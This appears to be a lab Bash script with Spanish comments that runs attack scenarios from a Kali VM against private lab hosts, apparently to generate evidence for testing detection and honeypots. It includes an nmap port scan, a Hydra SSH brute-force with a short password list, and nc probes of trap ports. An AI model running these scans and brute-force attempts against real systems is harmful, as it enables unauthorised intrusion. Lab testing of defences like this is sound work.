#!/bin/bash
# Ejecuta los escenarios de ataque desde la VM atacante (Kali).
# SOLO contra equipos del laboratorio propio.
# Uso: ./scripts/attack-scenarios.sh [portscan|bruteforce|honeypot|all]

ROUTER="172.17.50.107"
VICTIM="172.17.50.110"
OUT="evidencia-$(date +%Y%m%d-%H%M%S)"
mkdir -p "$OUT"

portscan() {
    echo "[*] Escaneo de puertos a $ROUTER"
    sudo nmap -sS -p 1-1000 "$ROUTER" | tee "$OUT/portscan.txt"
}

bruteforce() {
    echo "[*] Fuerza bruta SSH a $VICTIM (usuario testuser)"
    printf 'admin\n123456\npassword\nqwerty\nletmein\nroot\n' > "$OUT/pass.txt"
    hydra -l testuser -P "$OUT/pass.txt" -t 4 "ssh://$VICTIM" | tee "$OUT/bruteforce.txt"
}

honeypot() {
    echo "[*] Conexión a puertos trampa de $ROUTER"
    for p in 23 3389; do nc -vz -w 3 "$ROUTER" "$p" 2>&1 | tee -a "$OUT/honeypot.txt"; done
}

case "${1:-all}" in
    portscan)   portscan ;;
    bruteforce) bruteforce ;;
    honeypot)   honeypot ;;
    all)        portscan; sleep 5; bruteforce; sleep 5; honeypot ;;
    *) echo "Uso: $0 [portscan|bruteforce|honeypot|all]"; exit 1 ;;
esac
echo "[+] Salidas guardadas en $OUT/ (copiá lo que sirva a evidencia/)"
